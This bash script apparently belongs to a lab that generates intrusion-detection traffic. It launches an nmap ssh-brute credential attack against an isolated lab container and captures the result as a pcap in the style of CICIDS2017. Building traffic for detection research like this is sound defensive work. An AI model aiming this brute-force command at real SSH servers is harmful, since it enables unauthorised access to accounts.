#!/usr/bin/env bash
# SSH-Patator: credential-stuffing brute force against sshd on server-a (web.corp.lab,
# 10.10.10.10), using nmap's ssh-brute NSE script with a small lab-only user/password list
# (one entry, labuser/Pass123, is a real account — the rest are noise, same shape as
# CICIDS2017's own Patator captures), from the attacker container, captured on r1's
# servers-facing interface.
# Isolated lab only: internal networks, the lab's own container as the target, bounded run
# (fixed user/pass lists, --script-timeout caps the worst case).
# Usage: lab/attacks/ssh_patator.sh <prefix> -> writes lab/captures/<prefix>_ssh_patator.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
victim=10.10.10.10
init_capture
pick_attacker

echo "== SSH-Patator: ssh-brute over $(wc -l < attacks/wordlists/users.txt) users x $(wc -l < attacks/wordlists/passwords.txt) passwords =="
start_capture "${prefix}_ssh_patator"
$compose exec -T "$attacker" nmap -p22 --script ssh-brute \
  --script-args "userdb=/wordlists/users.txt,passdb=/wordlists/passwords.txt,ssh-brute.timeout=4s" \
  --script-timeout 180s "$victim" || true
stop_capture "${prefix}_ssh_patator"

echo "done: lab/captures/${prefix}_ssh_patator.pcap"